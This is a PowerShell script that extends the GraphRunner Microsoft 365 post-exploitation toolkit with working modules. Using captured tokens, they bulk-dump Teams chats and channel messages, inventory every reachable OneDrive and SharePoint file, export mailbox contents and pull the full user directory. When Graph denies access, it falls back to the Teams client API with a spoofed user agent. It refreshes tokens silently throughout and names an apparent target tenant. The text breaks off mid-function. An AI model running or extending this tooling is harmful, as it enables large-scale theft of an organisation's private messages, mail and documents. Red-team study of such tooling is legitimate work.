# GraphRunnerAdditional.ps1
# Additional modules that ride on GraphRunner's framework (tokens, refresh, style).
# Load AFTER GraphRunner.ps1:   . .\GraphRunner.ps1; . .\GraphRunnerAdditional.ps1
#
# Modules:
#   Get-TeamsChannelIds -Tokens $tokens [-OutFile channels.csv]
#       Lists every joined team with its channel names and channel IDs.
#
#   Get-TeamsMessages -Tokens $tokens [-GroupId <id>] [-OutFile teams-messages.csv]
#       Pulls ALL messages from every chat and every channel of every joined team.
#       With -GroupId, pulls messages from just that team's channels.
#       Channel enumeration falls back: Graph v1.0 -> beta -> native Teams client API.
#       CSV output: Type, Container, Channel, Timestamp, Sender, Message
#       Auto-refreshes tokens mid-run like the built-in modules.
#
#   Get-DriveInventory -Tokens $tokens [-OutFile drive-inventory.csv]
#       Lists every file you can access (OneDrive + joined groups + all visible sites).
#
#   Get-MailboxText -Tokens $tokens -Mailbox <mailbox> [-OutFile mailbox-text.csv]
#       Dumps every folder/message (plain text bodies) from a mailbox to CSV.
#
#   Search-CsvMailbox -Path <csv> -Word <term> [-OutFile hits.csv]
#       Searches the mailbox CSV for a term, every occurrence with context.
#
#   Get-AzureADUsersFull -Tokens $tokens [-OutFile AzureADUsersFull.csv]
#       Dumps every user with the FULL beta user schema (all attributes),
#       arrays flattened for CSV, union of all properties preserved.

function Get-TeamsChannelIds {
    <#
        .SYNOPSIS
            Lists every joined team with its channel names and channel IDs.
            Falls back to the native Teams client API when Graph enumeration is denied.
            Required Dependencies: GraphRunner.ps1
    #>

    param (
        [Parameter(Mandatory = $False)]
        [object[]]
        $Tokens = "",
        [Parameter(Mandatory = $False)]
        [string]
        $clientId = "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        [Parameter(Mandatory = $False)]
        [string]
        $OutFile = ""
    )

    if ($Tokens) {
        Write-Host -ForegroundColor Yellow "[*] Using the provided access tokens."
    }
    else {
        Write-Host -ForegroundColor Yellow "[*] Authenticating via Get-GraphTokens..."
        $tokens = Get-GraphTokens -ExternalCall
    }
    $accesstoken = $tokens.access_token
    [string]$refreshtoken = $tokens.refresh_token
    $headers = @{
        "Authorization" = "Bearer $accesstoken"
    }

    $teams = (Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/me/joinedTeams" -Headers $headers).value
    if (-not $teams) { Write-Host -ForegroundColor Red "[*] No joined teams."; return }
    Write-Host -ForegroundColor Yellow "[*] Teams to enumerate: $($teams.Count)"

    $headerN = $null
    $rows = @()
    foreach ($team in $teams) {
        Write-Host -ForegroundColor Cyan "[*] $($team.displayName) ($($team.id))"

        # Attempt 1 + 2: Graph v1.0 then beta
        $printed = $false
        foreach ($apiBase in @("https://graph.microsoft.com/v1.0", "https://graph.microsoft.com/beta")) {
            try {
                $channels = (Invoke-RestMethod -Uri "$apiBase/teams/$($team.id)/channels" -Headers $headers).value
                foreach ($ch in $channels) {
                    Write-Output ("{0} | {1} | {2}" -f $team.displayName, $ch.displayName, $ch.id)
                    $rows += [PSCustomObject]@{ TeamName = $team.displayName; ChannelName = $ch.displayName; ChannelId = $ch.id }
                    $printed = $true
                }
                break
            } catch {
                # denied on this surface, try next
            }
        }
        if ($printed) { continue }

        # Attempt 3: native Teams client API (spaces token + authz skypetoken)
        if (-not $headerN) {
            if (!$global:tenantid) { Write-Host -ForegroundColor Red "[*] No tenantid. Run Get-GraphTokens first."; continue }
            $ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.123 Safari/537.36"
            $body = @{
                client_id           = $clientId
                scope               = "https://api.spaces.skype.com/.default openid profile offline_access"
                grant_type          = "refresh_token"
                refresh_token       = $refreshtoken
                client_info         = 1
                "client-request-id" = (New-Guid).ToString()
            }
            try {
                $response2 = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$($global:tenantid)/oauth2/v2.0/token" -Method Post -ContentType "application/x-www-form-urlencoded;charset=utf-8" -Body $body
            } catch { Write-Host -ForegroundColor Red "[*] Spaces token refresh failed."; continue }
            $refreshtoken = [string]$response2.refresh_token
            $SStoken = $response2.access_token
            $headers3 = @{
                "Authorization" = "Bearer $SStoken"
                "User-Agent"    = $ua
                "Origin"        = "https://teams.microsoft.com"
            }
            try {
                $response6 = Invoke-WebRequest -Uri "https://teams.microsoft.com/api/authsvc/v1.0/authz" -Method POST -Headers $headers3 -ErrorAction Stop
                $skypeToken = ($response6.Content | ConvertFrom-Json).Tokens.skypeToken
                $headerN = @{ "Authorization" = "Bearer $SStoken"; "X-Skypetoken" = "$skypeToken"; "User-Agent" = $ua; "Origin" = "https://teams.microsoft.com" }
            } catch { Write-Host -ForegroundColor Red "[*] Authz failed: $($_.Exception.Message)"; continue }
        }
        try {
            $chanResponse = Invoke-WebRequest -Uri "https://teams.microsoft.com/api/mt/amer/beta/teams/$($team.id)/channels" -Method GET -Headers $headerN -ErrorAction Stop
            foreach ($ch in (($chanResponse.Content | ConvertFrom-Json))) {
                Write-Output ("{0} | {1} | {2}" -f $team.displayName, $ch.displayName, $ch.objectId)
                $rows += [PSCustomObject]@{ TeamName = $team.displayName; ChannelName = $ch.displayName; ChannelId = $ch.objectId }
            }
        } catch {
            Write-Host -ForegroundColor Red "[*] Native enumeration failed for $($team.displayName): $($_.Exception.Message)"
        }
    }

    if ($OutFile -and $rows.Count -gt 0) {
        $rows | Export-Csv $OutFile
        Write-Host -ForegroundColor Green "[*] Channel list written to $OutFile"
    }
}


function Get-TeamsMessages {
    <#
        .SYNOPSIS
            Pulls all Teams messages from all chats and all channels of all joined teams, saving to CSV.
            With -GroupId, pulls messages from just that team's channels.
            Required Dependencies: GraphRunner.ps1 (Invoke-RefreshGraphTokens, Get-GraphTokens)

        .PARAMETER Tokens
            Pass the $tokens global variable after authenticating

        .PARAMETER GroupId
            Optional. If supplied, pulls messages from just this team's channels (skips chats).

        .PARAMETER OutFile
            File to output the messages to. Default teams-messages.csv

        .EXAMPLE

            C:\PS> Get-TeamsMessages -Tokens $tokens
            C:\PS> Get-TeamsMessages -Tokens $tokens -GroupId 2f8ce2fc-99b3-4bdc-a51a-a326196b6911
    #>

    Param(
        [Parameter(Position = 0, Mandatory = $False)]
        [object[]]
        $Tokens = "",
        [Parameter(Position = 1, Mandatory = $False)]
        [string]
        $GroupId = "",
        [Parameter(Position = 2, Mandatory = $False)]
        [string]
        $OutFile = "teams_messages.csv",
        [Parameter(Mandatory = $False)]
        [Int]
        $RefreshInterval = 600,
        [Parameter(Mandatory=$False)]
        [ValidateSet("Yammer", "Outlook", "MSTeams", "Graph", "AzureCoreManagement", "AzureManagement", "MSGraph", "DODMSGraph", "Custom", "Substrate")]
        [String[]]
        $Client = "MSGraph",
        [Parameter(Mandatory = $False)]
        [String]
        $ClientID = "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        [Parameter(Mandatory = $False)]
        [String]
        $Resource = "https://graph.microsoft.com",
        [Parameter(Mandatory = $False)]
        [ValidateSet('Mac', 'Windows', 'AndroidMobile', 'iPhone')]
        [String]
        $Device = "Windows",
        [Parameter(Mandatory = $False)]
        [ValidateSet('Android', 'IE', 'Chrome', 'Firefox', 'Edge', 'Safari')]
        [String]
        $Browser = "Edge"
    )

    if ($Tokens) {
        Write-Host -ForegroundColor Yellow "[*] Using the provided access tokens."
    }
    else {
        # Login
        Write-Host -ForegroundColor Yellow "[*] First, you need to login."
        while ($auth -notlike "Yes") {
            Write-Host -ForegroundColor Cyan "[*] Do you want to authenticate now (yes/no)?"
            $answer = Read-Host
            $answer = $answer.ToLower()
            if ($answer -eq "yes" -or $answer -eq "y") {
                Write-Host -ForegroundColor Yellow "[*] Running Get-GraphTokens now..."
                $tokens = Get-GraphTokens -ExternalCall
                $auth = "Yes"
            } elseif ($answer -eq "no" -or $answer -eq "n") {
                Write-Host -ForegroundColor Yellow "[*] Quitting..."
                return
            } else {
                Write-Host -ForegroundColor Red "Invalid input. Please enter Yes or No."
            }
        }
    }

    $accesstoken = $tokens.access_token
    [string]$refreshToken = $tokens.refresh_token
    $headers = @{
        "Authorization" = "Bearer $accesstoken"
    }

    $startTime = Get-Date
    $refresh_Interval = [TimeSpan]::FromSeconds($RefreshInterval)
    $script:failures = @()
    $script:nativeHeaders = $null
    $ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.123 Safari/537.36"

    # CSV header written first so greps work even if the run dies early
    "Type,Container,Channel,Timestamp,Sender,Message" | Out-File -Encoding utf8 $OutFile
    function Add-Rows {
        param([string]$Type, [string]$Container, [string]$Channel, [object[]]$Messages)
        foreach ($m in $Messages) {
            $from = "unknown"
            if ($m.from.user.displayName) { $from = $m.from.user.displayName }
            elseif ($m.from.application.displayName) { $from = $m.from.application.displayName }
            $content = "$($m.body.content)" -replace "`r`n", " " -replace "`n", " "
            "$Type,""$Container"",""$Channel"",""$($m.createdDateTime)"",""$from"",""$content""" | Add-Content -Encoding utf8 $OutFile
        }
    }

    function Sender-Name($m) {
        if ($m.from.user.displayName) { return $m.from.user.displayName }
        if ($m.from.application.displayName) { return $m.from.application.displayName }
        return "unknown"
    }

    function Get-Paged {
        param([string]$Uri, [string]$Label)
        $items = @()
        $retried = $false
        do {
            $done = $false
            foreach ($try in 1..4) {
                try {
                    $r = Invoke-RestMethod -Uri $Uri -Headers $headers
                    $items += $r.value
                    if ($r.'@odata.nextLink') { $Uri = $r.'@odata.nextLink' } else { $Uri = $null }
                    $done = $true; break
                } catch {
                    if ($_.ErrorDetails.Message -match "429") {
                        Write-Host -ForegroundColor Red "[*] Being throttled... sleeping for 5 seconds"
                        Start-Sleep -Seconds 5
                    } else {
                        if (-not $retried) {
                            $retried = $true
                            Start-Sleep -Seconds 3
                            continue
                        }
                        $code = ($_.ErrorDetails.Message | ConvertFrom-Json).error.code
                        Write-Host -ForegroundColor Red "[*] Error [$code] retrieving $Label"
                        $script:failures += "[$code] $Label"
                        $Uri = $null; break
                    }
                }
            }
            if (-not $done -and -not $Uri) { break }
        } while ($Uri)
        return $items
    }

    # resolve target teams (GroupId = single team, otherwise everything joined)
    if ($GroupId) {
        $teams = (Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/me/joinedTeams" -Headers $headers).value |
            Where-Object { $_.id -eq $GroupId }
        if (-not $teams) {
            Write-Host -ForegroundColor Red "[-] Group $GroupId is not in your joined teams."
            return
        }
    } else {
        $teams = Get-Paged -Uri "https://graph.microsoft.com/v1.0/me/joinedTeams" -Label "joinedTeams"
    }
    Write-Host -ForegroundColor Yellow "[*] Teams to enumerate: $($teams.Count)"

    # ---- CHATS (full dump only) ----
    if (-not $GroupId) {
        Write-Host -ForegroundColor Yellow "[*] Enumerating chats..."
        $chats = Get-Paged -Uri "https://graph.microsoft.com/v1.0/me/chats?`$top=50&`$expand=members" -Label "chats"
        Write-Host -ForegroundColor Yellow "[*] Found $($chats.Count) chats."

        $ci = 0
        foreach ($chat in $chats) {
            $ci++
            if ((Get-Date) - $startTime -ge $refresh_Interval) {
                Write-Host -ForegroundColor Yellow "[*] Pausing script for token refresh..."
                $reftokens = Invoke-RefreshGraphTokens -RefreshToken $refreshToken -AutoRefresh -tenantid $global:tenantid -Resource $Resource -Client $Client -ClientID $ClientID -Browser $Browser -Device $Device
                $accesstoken = $reftokens.access_token
                $refreshToken = [string]$reftokens.refresh_token
                $headers.Authorization = "Bearer $($reftokens.access_token)"
                $startTime = Get-Date
                Write-Host -ForegroundColor Yellow "[*] Resuming script..."
            }
            $members = ($chat.members.email | Where-Object { $_ }) -join ','
            if (-not $members) { $members = ($chat.members.displayName | Where-Object { $_ }) -join ',' }
            if (-not $members) { $members = $chat.id }
            Write-Host -ForegroundColor Cyan "[$ci/$($chats.Count)] chat: $members"

            $msgs = Get-Paged -Uri "https://graph.microsoft.com/v1.0/chats/$($chat.id)/messages?`$top=50" -Label "chat $members"
            Add-Rows -Type "Chat" -Container $members -Channel "" -Messages $msgs
            Start-Sleep -Milliseconds 300
        }
    }

    # ---- CHANNELS ----
    Write-Host -ForegroundColor Yellow "[*] Enumerating channels for $($teams.Count) team(s)..."
    $ti = 0
    foreach ($team in $teams) {
        $ti++
        if ((Get-Date) - $startTime -ge $refresh_Interval) {
            Write-Host -ForegroundColor Yellow "[*] Pausing script for token refresh..."
            $reftokens = Invoke-RefreshGraphTokens -RefreshToken $refreshToken -AutoRefresh -tenantid $global:tenantid -Resource $Resource -Client $Client -ClientID $ClientID -Browser $Browser -Device $Device
            $accesstoken = $reftokens.access_token
            $refreshToken = [string]$reftokens.refresh_token
            $headers.Authorization = "Bearer $($reftokens.access_token)"
            $startTime = Get-Date
            Write-Host -ForegroundColor Yellow "[*] Resuming script..."
        }
        Write-Host -ForegroundColor Cyan "[$ti/$($teams.Count)] team: $($team.displayName)"

        # channel list: Graph v1.0 -> beta -> native Teams client API
        $channels = $null
        foreach ($apiBase in @("https://graph.microsoft.com/v1.0", "https://graph.microsoft.com/beta")) {
            try {
                $channels = (Invoke-RestMethod -Uri "$apiBase/teams/$($team.id)/channels" -Headers $headers).value
                break
            } catch { }
        }

        if (-not $channels) {
            # native fallback (teams.microsoft.com client API, same authz the Teams client uses)
            if (-not $script:nativeHeaders) {
                $body = @{
                    client_id           = $ClientID
                    scope               = "https://api.spaces.skype.com/.default openid profile offline_access"
                    grant_type          = "refresh_token"
                    refresh_token       = $refreshToken
                    client_info         = 1
                    "client-request-id" = (New-Guid).ToString()
                }
                try {
                    $r2 = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$($global:tenantid)/oauth2/v2.0/token" -Method Post -ContentType "application/x-www-form-urlencoded;charset=utf-8" -Body $body
                    $refreshToken = [string]$r2.refresh_token
                    $SStoken = $r2.access_token
                    $h3 = @{
                        "Authorization" = "Bearer $SStoken"
                        "User-Agent"    = $ua
                        "Origin"        = "https://teams.microsoft.com"
                    }
                    $r6 = Invoke-WebRequest -Uri "https://teams.microsoft.com/api/authsvc/v1.0/authz" -Method POST -Headers $h3 -ErrorAction Stop
                    $skypeToken = ($r6.Content | ConvertFrom-Json).Tokens.skypeToken
                    $script:nativeHeaders = @{
                        "Authorization" = "Bearer $SStoken"
                        "X-Skypetoken"  = "$skypeToken"
                        "User-Agent"    = $ua
                        "Origin"        = "https://teams.microsoft.com"
                    }
                } catch {
                    Write-Host -ForegroundColor Red "[*] Native fallback setup failed: $($_.Exception.Message)"
                }
            }
            if ($script:nativeHeaders) {
                try {
                    $chanResponse = Invoke-WebRequest -Uri "https://teams.microsoft.com/api/mt/amer/beta/teams/$($team.id)/channels" -Method GET -Headers $script:nativeHeaders -ErrorAction Stop
                    $nativeRaw = Invoke-RestMethod -Uri "https://teams.microsoft.com/api/mt/amer/beta/teams/$($team.id)/channels" -Headers $script:nativeHeaders
                    # normalize: native API uses objectId, the rest of the function expects id
                    $channels = $nativeRaw | ForEach-Object { [PSCustomObject]@{ id = $_.objectId; displayName = $_.displayName } }
                    Write-Host -ForegroundColor Yellow "[*] Channels retrieved via native Teams API."
                } catch {
                    Write-Host -ForegroundColor Red "[*] Native channel listing failed for $($team.displayName)."
                }
            }
        }

        if (-not $channels) {
            Write-Host -ForegroundColor Red "[-] Could not enumerate channels for $($team.displayName). Skipping."
            continue
        }

        foreach ($channel in $channels) {
            if ((Get-Date) - $startTime -ge $refresh_Interval) {
                Write-Host -ForegroundColor Yellow "[*] Pausing script for token refresh..."
                $reftokens = Invoke-RefreshGraphTokens -RefreshToken $refreshToken -AutoRefresh -tenantid $global:tenantid -Resource $Resource -Client $Client -ClientID $ClientID -Browser $Browser -Device $Device
                $accesstoken = $reftokens.access_token
                $refreshToken = [string]$reftokens.refresh_token
                $headers.Authorization = "Bearer $($reftokens.access_token)"
                $startTime = Get-Date
            }
            $cid = [uri]::EscapeDataString("$($channel.id)")
            $msgs = Get-Paged -Uri "https://graph.microsoft.com/v1.0/teams/$($team.id)/channels/$cid/messages?`$top=50" -Label "$($team.displayName)/$($channel.displayName)"
            if ($msgs.Count -gt 0) { Write-Host "    $($channel.displayName): $($msgs.Count) messages" }
            Add-Rows -Type "Channel" -Container $team.displayName -Channel $channel.displayName -Messages $msgs
            Start-Sleep -Milliseconds 300
        }
    }

    Write-Host -ForegroundColor Green "`n[*] Done. Messages written to $OutFile"
    $count = (Get-Content $OutFile | Measure-Object -Line).Lines - 1
    Write-Host -ForegroundColor Green "[*] Total messages: $count"

    if ($script:failures.Count -gt 0) {
        Write-Host -ForegroundColor Red "[!] $($script:failures.Count) request(s) failed:"
        foreach ($f in $script:failures) { Write-Host -ForegroundColor Red "    $f" }
    }
}


function Get-DriveInventory {
    <#
        .SYNOPSIS
            CSV of EVERY file you can access: your OneDrive, joined groups' libraries,
            AND every visible SharePoint/OneDrive site (129+) - all in one pass.
            Author: ctrl.cyber
            License: MIT
            Required Dependencies: GraphRunner.ps1 (Get-SharePointSiteURLs, Invoke-RefreshGraphTokens, Get-GraphTokens)

        .DESCRIPTION
            Coverage: own OneDrive + joined teams' libraries + ALL visible SharePoint sites
            (via Get-SharePointSiteURLs search discovery). Deduplicated by drive ID.
            Output columns: DriveName, Path, Name, SizeBytes, LastModified, DriveItemId, WebUrl
            DriveItemId feeds Invoke-DriveFileDownload.
            Handles 429 (30s backoff), mid-run token refresh, incremental CSV writes.

        .PARAMETER Tokens

            Pass the $tokens global variable after authenticating

        .PARAMETER OutFile

            File to output the file listing to. Default drive-inventory.csv

        .PARAMETER RefreshInterval

            Seconds between mid-run token refreshes. Default 600

        .EXAMPLE

            C:\PS> Get-DriveInventory -Tokens $tokens
            C:\PS> Get-DriveInventory -Tokens $tokens -OutFile drive-inventory.csv
    #>

    Param(
        [Parameter(Position = 0, Mandatory = $False)]
        [object[]]
        $Tokens = "",
        [Parameter(Position = 1, Mandatory = $False)]
        [string]
        $OutFile = "drive-inventory.csv",
        [Parameter(Mandatory = $False)]
        [Int]
        $RefreshInterval = 600,
        [Parameter(Mandatory=$False)]
        [ValidateSet("Yammer", "Outlook", "MSTeams", "Graph", "AzureCoreManagement", "AzureManagement", "MSGraph", "DODMSGraph", "Custom", "Substrate")]
        [String[]]
        $Client = "MSGraph",
        [Parameter(Mandatory = $False)]
        [String]
        $ClientID = "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        [Parameter(Mandatory = $False)]
        [String]
        $Resource = "https://graph.microsoft.com",
        [Parameter(Mandatory = $False)]
        [ValidateSet('Mac', 'Windows', 'AndroidMobile', 'iPhone')]
        [String]
        $Device = "Windows",
        [Parameter(Mandatory = $False)]
        [ValidateSet('Android', 'IE', 'Chrome', 'Firefox', 'Edge', 'Safari')]
        [String]
        $Browser = "Edge"
    )

    if ($Tokens) {
        Write-Host -ForegroundColor Yellow "[*] Using the provided access tokens."
    }
    else {
        # Login
        Write-Host -ForegroundColor Yellow "[*] First, you need to login."
        while ($auth -notlike "Yes") {
            Write-Host -ForegroundColor Cyan "[*] Do you want to authenticate now (yes/no)?"
            $answer = Read-Host
            $answer = $answer.ToLower()
            if ($answer -eq "yes" -or $answer -eq "y") {
                Write-Host -ForegroundColor Yellow "[*] Running Get-GraphTokens now..."
                $tokens = Get-GraphTokens -ExternalCall
                $auth = "Yes"
            } elseif ($answer -eq "no" -or $answer -eq "n") {
                Write-Host -ForegroundColor Yellow "[*] Quitting..."
                return
            } else {
                Write-Host -ForegroundColor Red "Invalid input. Please enter Yes or No."
            }
        }
    }

    $accesstoken = $tokens.access_token
    [string]$refreshToken = $tokens.refresh_token
    $headers = @{
        "Authorization" = "Bearer $accesstoken"
    }

    $startTime = Get-Date
    $refresh_Interval = [TimeSpan]::FromSeconds($RefreshInterval)

    $csv = $OutFile
    "DriveName,Path,Name,SizeBytes,LastModified,DriveItemId,WebUrl" | Out-File -Encoding utf8 $csv

    $script:failures = @()
    $script:nativeHeaders = $null
    $ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.123 Safari/537.36"

    function Test-TokenRefresh {
        if ((Get-Date) - $startTime -ge $refresh_Interval) {
            Write-Host -ForegroundColor Yellow "[*] Pausing script for token refresh..."
            $reftokens = Invoke-RefreshGraphTokens -RefreshToken $refreshToken -AutoRefresh -tenantid $global:tenantid -Resource $Resource -Client $Client -ClientID $ClientID -Browser $Browser -Device $Device
            $headers.Authorization = "Bearer $($reftokens.access_token)"
            Set-Variable -Name refreshToken -Value ([string]$reftokens.refresh_token) -Scope 1
            Set-Variable -Name startTime -Value (Get-Date) -Scope 1
            Write-Host -ForegroundColor Yellow "[*] Resuming script..."
        }
    }

    function Get-PagedDelta {
        param([string]$DriveId)
        $items = @()
        $u = "https://graph.microsoft.com/v1.0/drives/$DriveId/root/delta?`$select=name,parentReference,file,folder,size,lastModifiedDateTime,webUrl"
        while ($u) {
            $done = $false
            foreach ($try in 1..5) {
                try {
                    $r = Invoke-RestMethod -Uri $u -Headers $headers -ErrorAction Stop
                    $items += $r.value
                    if ($r.'@odata.nextLink') { $u = $r.'@odata.nextLink' }
                    elseif ($r.'@odata.deltaLink') { $u = $null }
                    else { $u = $null }
                    $done = $true; break
                } catch {
                    if ($_.ErrorDetails.Message -match "429") {
                        $w = 30 * $try
                        Write-Host -ForegroundColor Yellow "    [429] throttled, waiting $w s..."
                        Start-Sleep -Seconds $w
                    } else {
                        $code = ($_.ErrorDetails.Message | ConvertFrom-Json).error.code
                        Write-Host -ForegroundColor Red "[*] Error [$code] enumerating drive $DriveId"
                        $script:failures += "[$code] drive $DriveId"
                        $u = $null; break
                    }
                }
            }
            if (-not $done -and -not $u) { break }
        }
        return $items
    }

    # ---- discover all drives, deduplicated ----
    $allDrives = [ordered]@{}

    Test-TokenRefresh

    # 1. own OneDrive
    try {
        foreach ($d in (Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/me/drives" -Headers $headers -ErrorAction Stop).value) {
            $allDrives[$d.id] = @{ DriveName = "MyOneDrive"; Drive = $d }
        }
    } catch {
        Write-Host -ForegroundColor DarkGray "[*] own OneDrive lookup failed"
    }

    # 2. joined teams' group libraries
    foreach ($t in (Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/me/joinedTeams" -Headers $headers -ErrorAction SilentlyContinue).value) {
        try {
            foreach ($d in (Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/groups/$($t.id)/drives" -Headers $headers -ErrorAction Stop).value) {
                if (-not $allDrives.Contains($d.id)) { $allDrives[$d.id] = @{ DriveName = $t.displayName; Drive = $d } }
            }
        } catch { }
    }

    Test-TokenRefresh

    # 3. ALL visible SharePoint/OneDrive sites (search discovery, covers non-group sites)
    Write-Host -ForegroundColor Yellow "[*] Discovering all visible sites via search..."
    $siteUrls = Get-SharePointSiteURLs -Tokens $tokens
    $host_name = "luxgroupau.sharepoint.com"
    foreach ($u in $siteUrls) {
        if ($u -match "^https://([^/]+)/") { $host_name = $Matches[1]; break }
    }

    $sitePaths = @{}
    foreach ($u in $siteUrls) {
        if ($u -match "/(?:sites|personal)/([^/]+?)(/|$)") {
            $sitePaths[$Matches[1]] = $true
        }
    }
    Write-Host -ForegroundColor Yellow "[*] $($sitePaths.Keys.Count) unique sites discovered."

    $si = 0
    foreach ($sitePath in $sitePaths.Keys) {
        $si++
        Test-TokenRefresh

        try {
            $site = Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/sites/$($host_name):/sites/$sitePath`?`$select=id,displayName,webUrl" -Headers $headers -ErrorAction Stop
        } catch {
            Write-Host -ForegroundColor DarkGray "[$si] site $sitePath not resolvable (denied/removed)"
            $script:failures += "[Denied] site $sitePath"
            continue
        }

        $drives = $null
        foreach ($apiBase in @("https://graph.microsoft.com/v1.0", "https://graph.microsoft.com/beta")) {
            try {
                $drives = (Invoke-RestMethod -Uri "$apiBase/sites/$($site.id)/drives" -Headers $headers -ErrorAction Stop).value
                break
            } catch { }
        }
        if (-not $drives) {
            Write-Host -ForegroundColor DarkGray "[$si] $($site.displayName): no drives readable"
            $script:failures += "[NoDrives] site $sitePath"
            continue
        }

        foreach ($d in $drives) {
            if (-not $allDrives.Contains($d.id)) { $allDrives[$d.id] = @{ DriveName = $site.displayName; Drive = $d } }
        }
        Start-Sleep -Milliseconds 200
    }

    Write-Host -ForegroundColor Yellow "[*] Unique drives discovered: $($allDrives.Count)"

    # ---- delta walk every unique drive ----
    $totalFiles = 0
    $di = 0
    foreach ($driveEntry in $allDrives.Values) {
        $di++
        Test-TokenRefresh
        $d = $driveEntry.Drive
        $driveName = $driveEntry.DriveName
        Write-Host -ForegroundColor Cyan "[$di] drive: $driveName | $($d.webUrl)"

        $items = Get-PagedDelta -DriveId $d.id
        $count = 0
        foreach ($item in $items) {
            if ($item.folder) { continue }
            $count++
            $totalFiles++
            $path = "$($item.parentReference.path)" -replace ".*/root:", ""
            if (-not $item.id) {
                # heal empty-id items (sync placeholders) by resolving via path
                try {
                    $rel = "$path/$($item.name)"
                    $enc = [uri]::EscapeDataString($rel)
                    $real = Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/drives/$($d.id)/root:$enc" -Headers $headers -ErrorAction Stop
                    $item.id = $real.id
                } catch {
                    $script:failures += "[NoId] $driveName$path/$($item.name)"
                    continue
                }
            }
            $row = '"{0}","{1}","{2}","{3}","{4}","{5}:{6}","{7}"' -f `
                ($driveName -replace '"', "'"), ($path -replace '"', "'"), `
                ("$($item.name)" -replace '"', "'"), $item.size, `
                $item.lastModifiedDateTime, $d.id, $item.id, ("$($item.webUrl)" -replace '"', "'")
            Add-Content -Path $csv -Value $row -Encoding utf8
        }
        Write-Host "    files: $count"
        Start-Sleep -Milliseconds 300
    }

    Write-Host -ForegroundColor Green "`n[*] Done. $totalFiles files across $totalDrives drives -> $csv"
    if ($script:failures.Count -gt 0) {
        Write-Host -ForegroundColor Red "[!] $($script:failures.Count) request(s) failed:"
        foreach ($f in $script:failures) { Write-Host -ForegroundColor Red "    $f" }
    }
}


function Get-GraphErrorHint {
    param([int]$StatusCode)
    switch ($StatusCode) {
        400 { "bad request — record data possibly malformed" }
        401 { "token invalid or expired — re-authenticate" }
        403 { "access denied — insufficient mailbox rights" }
        404 { "not found — folder/mailbox does not exist" }
        429 { "throttled — retry in a few seconds" }
        500 { "server-side error" }
        503 { "service unavailable — throttled or offline" }
        default { "HTTP $StatusCode" }
    }
}


function Get-MailboxText {
    <#
        .SYNOPSIS
            Fetch a mailbox's messages (plain text bodies) from ALL folders —
            top-level AND nested child folders — export to CSV for Search-CsvMailbox.
            Author: ctrl.cyber
            License: MIT
            Required Dependencies: GraphRunner.ps1 (Invoke-RefreshGraphTokens, Get-GraphTokens)

        .DESCRIPTION
            Discovers folders (falls back to well-known folder list), dumps messages
            with plain text bodies, recurses into nested folders, and auto-refreshes
            tokens mid-run like the built-in modules.
            Works with Mail.Read / Mail.ReadWrite on your own mailbox, or
            Mail.Read.Shared on another user's mailbox.

        .PARAMETER Tokens

            Pass the $tokens global variable after authenticating

        .PARAMETER Mailbox

            The mailbox UPN to read (e.g. user@luxgroupau.onmicrosoft.com)

        .PARAMETER OutFile

            File to output the messages to. Default mailbox-text.csv

        .PARAMETER Top

            Messages per page. Default 200

        .EXAMPLE

            C:\PS> Get-MailboxText -Tokens $tokens -Mailbox user@luxgroupau.onmicrosoft.com
    #>

    Param(
        [Parameter(Position = 0, Mandatory = $False)]
        [object[]]
        $Tokens = "",
        [Parameter(Position = 1, Mandatory = $True)]
        [string]
        $Mailbox,
        [Parameter(Position = 2, Mandatory = $False)]
        [string]
        $OutFile = "mailbox-text.csv",
        [Parameter(Mandatory = $False)]
        [int]
        $Top = 200,
        [Parameter(Mandatory = $False)]
        [Int]
        $RefreshInterval = 600,
        [Parameter(Mandatory=$False)]
        [ValidateSet("Yammer", "Outlook", "MSTeams", "Graph", "AzureCoreManagement", "AzureManagement", "MSGraph", "DODMSGraph", "Custom", "Substrate")]
        [String[]]
        $Client = "MSGraph",
        [Parameter(Mandatory = $False)]
        [String]
        $ClientID = "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        [Parameter(Mandatory = $False)]
        [String]
        $Resource = "https://graph.microsoft.com",
        [Parameter(Mandatory = $False)]
        [ValidateSet('Mac', 'Windows', 'AndroidMobile', 'iPhone')]
        [String]
        $Device = "Windows",
        [Parameter(Mandatory = $False)]
        [ValidateSet('Android', 'IE', 'Chrome', 'Firefox', 'Edge', 'Safari')]
        [String]
        $Browser = "Edge"
    )

    if ($Tokens) {
        Write-Host -ForegroundColor Yellow "[*] Using the provided access tokens."
    }
    else {
        # Login
        Write-Host -ForegroundColor Yellow "[*] First, you need to login."
        Write-Host -ForegroundColor Yellow "[*] If you already have tokens you can use the -Tokens parameter to pass them to this function."
        while ($auth -notlike "Yes") {
            Write-Host -ForegroundColor Cyan "[*] Do you want to authenticate now (yes/no)?"
            $answer = Read-Host
            $answer = $answer.ToLower()
            if ($answer -eq "yes" -or $answer -eq "y") {
                Write-Host -ForegroundColor Yellow "[*] Running Get-GraphTokens now..."
                $tokens = Get-GraphTokens -ExternalCall
                $auth = "Yes"
            } elseif ($answer -eq "no" -or $answer -eq "n") {
                Write-Host -ForegroundColor Yellow "[*] Quitting..."
                return
            } else {
                Write-Host -ForegroundColor Red "Invalid input. Please enter Yes or No."
            }
        }
    }

    $accesstoken = $tokens.access_token
    [string]$refreshToken = $tokens.refresh_token
    $headers = @{
        "Authorization" = "Bearer $accesstoken"
        "Prefer"        = 'outlook.body-content-type="Text"'
    }

    $startTime = Get-Date
    $refresh_Interval = [TimeSpan]::FromSeconds($RefreshInterval)

    $rows = @()

    function Get-GraphErrorHint {
        param([int]$StatusCode)
        switch ($StatusCode) {
            400 { "bad request — record data possibly malformed" }
